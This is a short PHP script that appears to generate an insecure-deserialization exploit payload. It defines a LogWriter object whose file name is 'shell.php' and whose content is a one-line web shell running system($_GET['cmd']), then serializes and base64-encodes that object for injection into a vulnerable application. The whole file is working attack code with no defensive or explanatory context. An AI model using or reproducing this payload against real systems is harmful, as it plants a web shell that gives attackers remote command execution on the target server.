<?php
class LogWriter
{
    public $logFile = "shell.php";
    public $logData = "<?php system(\$_GET['cmd']); ?>";
}

$payload = new LogWriter();
echo base64_encode(serialize($payload));
?>